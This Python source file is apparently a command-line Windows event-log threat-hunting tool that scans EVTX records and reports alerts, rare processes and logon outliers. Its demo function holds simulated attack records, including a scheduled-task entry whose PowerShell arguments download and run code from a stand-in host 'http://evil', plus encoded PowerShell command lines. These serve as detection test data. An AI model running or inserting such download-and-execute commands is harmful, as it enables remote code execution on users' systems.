#!/usr/bin/env python3
from __future__ import annotations

import argparse
import json
from collections import Counter, defaultdict
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any, Dict, List, Optional

from rich import box
from rich.console import Console
from rich.table import Table

from engine import DetectionEngine
from hunt import build_user_timeline, hunt_logon_outliers, hunt_rare_processes, hunt_suspicious_parent_child
from parser import iter_evtx_records

SEVERITY_ORDER = {"low": 1, "medium": 2, "high": 3, "critical": 4}
SEVERITY_COLORS = {
    "low": "green",
    "medium": "yellow",
    "high": "red",
    "critical": "bold bright_red",
}


def build_demo_events() -> List[Dict[str, Any]]:
    base = datetime(2026, 1, 15, 12, 0, 0, tzinfo=timezone.utc)
    events: List[Dict[str, Any]] = []

    # 4625 brute-force burst: 5 failed logons for same user within 60s
    for i in range(5):
        events.append(
            {
                "event_id": 4625,
                "timestamp": (base + timedelta(seconds=i * 10)).isoformat().replace("+00:00", "Z"),
                "computer": "WORKSTATION-01",
                "channel": "Security",
                "record_id": 1000 + i,
                "event_data": {
                    "TargetUserName": "administrator",
                    "IpAddress": "10.0.0.55",
                    "LogonType": "3",
                    "Status": "0xC000006D",
                    "SubjectUserName": "WORKSTATION-01$",
                },
            }
        )

    # 4688 encoded PowerShell
    events.append(
        {
            "event_id": 4688,
            "timestamp": (base + timedelta(minutes=2)).isoformat().replace("+00:00", "Z"),
            "computer": "WORKSTATION-01",
            "channel": "Security",
            "record_id": 2001,
            "event_data": {
                "SubjectUserName": "jdoe",
                "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "CommandLine": "powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
                "ParentProcessName": r"C:\Windows\explorer.exe",
            },
        }
    )

    # 4624 RDP logon
    events.append(
        {
            "event_id": 4624,
            "timestamp": (base + timedelta(minutes=3)).isoformat().replace("+00:00", "Z"),
            "computer": "WORKSTATION-01",
            "channel": "Security",
            "record_id": 3001,
            "event_data": {
                "TargetUserName": "jdoe",
                "LogonType": "10",
                "IpAddress": "192.168.1.50",
                "WorkstationName": "LAPTOP-ATTACKER",
                "SubjectUserName": "-",
            },
        }
    )

    # 4698 suspicious scheduled task
    events.append(
        {
            "event_id": 4698,
            "timestamp": (base + timedelta(minutes=4)).isoformat().replace("+00:00", "Z"),
            "computer": "WORKSTATION-01",
            "channel": "Security",
            "record_id": 4001,
            "event_data": {
                "SubjectUserName": "jdoe",
                "TaskName": r"\Updater\Persistence",
                "TaskContent": "<Task><Actions><Exec><Command>powershell.exe</Command><Arguments>-nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://evil')</Arguments></Exec></Actions></Task>",
            },
        }
    )

    # Multi-stage attack chain for svc_backup (trace-user demo)
    chain_base = base + timedelta(minutes=10)
    for i in range(5):
        events.append(
            {
                "event_id": 4625,
                "timestamp": (chain_base + timedelta(seconds=i * 8)).isoformat().replace("+00:00", "Z"),
                "computer": "FILESERVER-01",
                "channel": "Security",
                "record_id": 5000 + i,
                "event_data": {
                    "TargetUserName": "svc_backup",
                    "IpAddress": "198.51.100.44",
                    "LogonType": "10",
                    "Status": "0xC000006D",
                    "SubjectUserName": "FILESERVER-01$",
                },
            }
        )
    events.append(
        {
            "event_id": 4624,
            "timestamp": (chain_base + timedelta(minutes=1)).isoformat().replace("+00:00", "Z"),
            "computer": "FILESERVER-01",
            "channel": "Security",
            "record_id": 5100,
            "event_data": {
                "TargetUserName": "svc_backup",
                "LogonType": "10",
                "IpAddress": "198.51.100.44",
                "WorkstationName": "VPN-CLIENT-44",
                "SubjectUserName": "-",
            },
        }
    )
    events.append(
        {
            "event_id": 4672,
            "timestamp": (chain_base + timedelta(minutes=1, seconds=5)).isoformat().replace("+00:00", "Z"),
            "computer": "FILESERVER-01",
            "channel": "Security",
            "record_id": 5200,
            "event_data": {
                "SubjectUserName": "svc_backup",
                "PrivilegeList": "SeDebugPrivilege SeBackupPrivilege SeRestorePrivilege",
            },
        }
    )
    events.append(
        {
            "event_id": 4688,
            "timestamp": (chain_base + timedelta(minutes=2)).isoformat().replace("+00:00", "Z"),
            "computer": "FILESERVER-01",
            "channel": "Security",
            "record_id": 5300,
            "event_data": {
                "SubjectUserName": "svc_backup",
                "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "CommandLine": "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
                "ParentProcessName": r"C:\Windows\System32\services.exe",
            },
        }
    )
    events.append(
        {
            "event_id": 4698,
            "timestamp": (chain_base + timedelta(minutes=3)).isoformat().replace("+00:00", "Z"),
            "computer": "FILESERVER-01",
            "channel": "Security",
            "record_id": 5400,
            "event_data": {
                "SubjectUserName": "svc_backup",
                "TaskName": r"\Microsoft\Windows\Maintenance\SvcBackupPersist",
                "TaskContent": "<Task><Actions><Exec><Command>powershell.exe</Command><Arguments>-enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=</Arguments></Exec></Actions></Task>",
            },
        }
    )

    return events


def filter_alerts_by_severity(alerts: List[Dict[str, Any]], severity: Optional[str]) -> List[Dict[str, Any]]:
    if not severity:
        return alerts
    sev = severity.lower()
    threshold = SEVERITY_ORDER.get(sev)
    if threshold is None:
        return alerts
    return [a for a in alerts if SEVERITY_ORDER.get(str(a.get("severity", "")).lower(), 0) >= threshold]


def render_alerts_table(console: Console, alerts: List[Dict[str, Any]]) -> None:
    table = Table(
        title="Threat Hunt Alerts",
        box=box.SIMPLE_HEAVY,
        expand=False,
        width=120,
        show_lines=False,
        header_style="bold cyan",
    )
    table.add_column("Timestamp", style="dim", width=20, no_wrap=True, overflow="ellipsis")
    table.add_column("Severity", width=8, no_wrap=True)
    table.add_column("Rule ID", width=24, no_wrap=True, overflow="ellipsis")
    table.add_column("MITRE", width=12, no_wrap=True, overflow="ellipsis")
    table.add_column("User", width=16, no_wrap=True, overflow="ellipsis")
    table.add_column("Details", width=32, overflow="fold")

    for a in alerts:
        sev = str(a.get("severity", "")).lower()
        color = SEVERITY_COLORS.get(sev, "white")
        ts = str(a.get("timestamp", ""))[:19].replace("T", " ")
        detail = str(a.get("detail") or a.get("summary") or "")
        detail = " ".join(detail.split())
        table.add_row(
            ts,
            f"[{color}]{sev.upper()}[/{color}]",
            str(a.get("rule_id", "")),
            str(a.get("technique", "")),
            str(a.get("user", "")),
            detail,
        )

    if not alerts:
        console.print("[green]No alerts matched the selected criteria.[/green]")
        return
    console.print(table)


def render_stats(console: Console, result: Dict[str, Any], alerts: List[Dict[str, Any]]) -> None:
    total = result.get("total_events", 0)
    suppressed = result.get("suppressed_events", 0)
    event_counts: Dict[int, int] = result.get("event_id_counts", {})

    summary = Table(title="Scan Summary", box=box.SIMPLE, width=60, header_style="bold magenta")
    summary.add_column("Metric", style="bold")
    summary.add_column("Value", justify="right")
    summary.add_row("Total events scanned", str(total))
    summary.add_row("Suppressed events", str(suppressed))
    summary.add_row("Alerts", str(len(alerts)))
    console.print(summary)

    top_ids = Counter(event_counts).most_common(10)
    eid_table = Table(title="Top Event IDs", box=box.SIMPLE, width=60, header_style="bold magenta")
    eid_table.add_column("Event ID", justify="right")
    eid_table.add_column("Count", justify="right")
    for eid, count in top_ids:
        eid_table.add_row(str(eid), str(count))
    if top_ids:
        console.print(eid_table)

    sev_counts = Counter(str(a.get("severity", "unknown")).lower() for a in alerts)
    sev_table = Table(title="Alerts by Severity", box=box.SIMPLE, width=60, header_style="bold magenta")
    sev_table.add_column("Severity")
    sev_table.add_column("Count", justify="right")
    for sev in ["critical", "high", "medium", "low"]:
        if sev in sev_counts:
            sev_table.add_row(sev.upper(), str(sev_counts[sev]))
    for sev, count in sev_counts.items():
        if sev not in SEVERITY_ORDER:
            sev_table.add_row(sev.upper(), str(count))
    if alerts:
        console.print(sev_table)

    tactic_counts = Counter(str(a.get("tactic", "Unknown")) for a in alerts)
    tactic_table = Table(title="Alerts by MITRE Tactic", box=box.SIMPLE, width=60, header_style="bold magenta")
    tactic_table.add_column("Tactic")
    tactic_table.add_column("Count", justify="right")
    for tactic, count in tactic_counts.most_common():
        tactic_table.add_row(tactic, str(count))
    if alerts:
        console.print(tactic_table)


def export_json(alerts: List[Dict[str, Any]], out_path: str | Path) -> None:
    path = Path(out_path)
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", encoding="utf-8") as f:
        json.dump(alerts, f, indent=2, ensure_ascii=False)


def _collect_events(args: argparse.Namespace) -> List[Dict[str, Any]]:
    if args.demo:
        return build_demo_events()
    evtx_path = Path(args.evtx_file)
    return list(iter_evtx_records(evtx_path))


def render_hunt_tables(console: Console, events: List[Dict[str, Any]], engine: DetectionEngine) -> None:
    # Hunt across non-allowlisted records
    filtered = [e for e in events if not engine.is_suppressed(e)]

    rare = hunt_rare_processes(filtered)
    rare_table = Table(title="Rare Process Executions (4688)", box=box.SIMPLE_HEAVY, width=120, header_style="bold cyan")
    rare_table.add_column("Process Path", width=46, overflow="fold")
    rare_table.add_column("Count", justify="right", width=6)
    rare_table.add_column("User", width=16, overflow="ellipsis")
    rare_table.add_column("Sample CommandLine", width=44, overflow="fold")
    for r in rare[:25]:
        rare_table.add_row(
            str(r["process_path"]),
            str(r["execution_count"]),
            str(r.get("user", "")),
            " ".join(str(r.get("sample_command_line", "")).split()),
        )
    if rare:
        console.print(rare_table)
    else:
        console.print("[green]No rare process executions found.[/green]")

    chains = hunt_suspicious_parent_child(filtered)
    chain_table = Table(title="Suspicious Parent-Child Chains (4688)", box=box.SIMPLE_HEAVY, width=120, header_style="bold cyan")
    chain_table.add_column("Timestamp", width=20, no_wrap=True)
    chain_table.add_column("User", width=14, overflow="ellipsis")
    chain_table.add_column("Parent", width=24, overflow="fold")
    chain_table.add_column("Child", width=24, overflow="fold")
    chain_table.add_column("CommandLine", width=30, overflow="fold")
    for c in chains[:25]:
        chain_table.add_row(
            str(c.get("timestamp", ""))[:19].replace("T", " "),
            str(c.get("user", "")),
            str(c.get("parent_process", "")),
            str(c.get("child_process", "")),
            " ".join(str(c.get("command_line", "")).split()),
        )
    if chains:
        console.print(chain_table)
    else:
        console.print("[green]No suspicious parent-child chains found.[/green]")

    outliers = hunt_logon_outliers(filtered)
    out_table = Table(title="Logon Outliers (4624, Type 3/10)", box=box.SIMPLE_HEAVY, width=120, header_style="bold cyan")
    out_table.add_column("TargetUser", width=24, overflow="ellipsis")
    out_table.add_column("LogonType", width=10, justify="right")
    out_table.add_column("IpAddress", width=24, overflow="ellipsis")
    out_table.add_column("Count", width=8, justify="right")
    for o in outliers[:25]:
        out_table.add_row(str(o["target_user"]), str(o["logon_type"]), str(o["ip_address"]), str(o["count"]))
    if outliers:
        console.print(out_table)
    else:
        console.print("[green]No logon outliers found.[/green]")


def render_user_timeline(console: Console, events: List[Dict[str, Any]], username: str) -> None:
    timeline = build_user_timeline(events, username)
    table = Table(title=f"Kill-Chain Timeline: {username}", box=box.SIMPLE_HEAVY, width=120, header_style="bold cyan")
    table.add_column("Timestamp", width=20, no_wrap=True)
    table.add_column("Event ID", width=8, justify="right")
    table.add_column("Action / Phase", width=24, overflow="fold")
    table.add_column("Process / Source IP", width=26, overflow="fold")
    table.add_column("Details", width=34, overflow="fold")
    for item in timeline:
        table.add_row(
            str(item.get("timestamp", ""))[:19].replace("T", " "),
            str(item.get("event_id", "")),
            str(item.get("action", "")),
            str(item.get("source", "")),
            " ".join(str(item.get("details", "")).split()),
        )
    if timeline:
        console.print(table)
    else:
        console.print(f"[yellow]No timeline events found for user '{username}'.[/yellow]")


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="Hayabusa-inspired Mini EVTX Threat Hunter CLI",
    )
    p.add_argument("evtx_file", nargs="?", help="Path to .evtx file (required unless --demo)")
    p.add_argument("--rules", default="rules", help="Path to rules directory (default: rules)")
    p.add_argument("--allowlist", default="allowlist.yml", help="Path to allowlist YAML (default: allowlist.yml)")
    p.add_argument("--severity", choices=["low", "medium", "high", "critical"], help="Minimum severity filter")
    p.add_argument("--stats", action="store_true", help="Display summary statistics")
    p.add_argument("--json-out", dest="json_out", help="Export matched alerts as JSON")
    p.add_argument("--demo", action="store_true", help="Run demo with simulated attack records")
    p.add_argument("--hunt", action="store_true", help="Run proactive anomaly/frequency stacking hunts")
    p.add_argument("--trace-user", dest="trace_user", help="Reconstruct kill-chain timeline for a user (case-insensitive)")
    return p.parse_args()


def main() -> int:
    args = parse_args()
    console = Console(width=120)

    if not args.demo and not args.evtx_file:
        console.print("[red]Error:[/red] evtx_file is required unless --demo is provided.")
        return 2

    engine = DetectionEngine(rules_dir=args.rules, allowlist_path=args.allowlist)

    if args.demo:
        events = build_demo_events()
        result = engine.scan(events)
        console.print("[bold cyan]Demo mode:[/bold cyan] simulated attack records processed through DetectionEngine.")
    else:
        evtx_path = Path(args.evtx_file)
        if not evtx_path.exists():
            console.print(f"[red]Error:[/red] EVTX file not found: {evtx_path}")
            return 2
        events = list(iter_evtx_records(evtx_path))
        result = engine.scan(events)

    alerts = filter_alerts_by_severity(result.get("alerts", []), args.severity)
    render_alerts_table(console, alerts)

    if args.stats:
        console.print()
        render_stats(console, result, alerts)

    if args.hunt:
        console.print()
        hunt_events = events if (args.demo or 'events' in locals()) else _collect_events(args)
        render_hunt_tables(console, hunt_events, engine)

    if args.trace_user:
        console.print()
        trace_events = events if (args.demo or 'events' in locals()) else _collect_events(args)
        render_user_timeline(console, trace_events, args.trace_user)

    if args.json_out:
        export_json(alerts, args.json_out)
        console.print(f"[green]Exported {len(alerts)} alert(s) to {args.json_out}[/green]")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
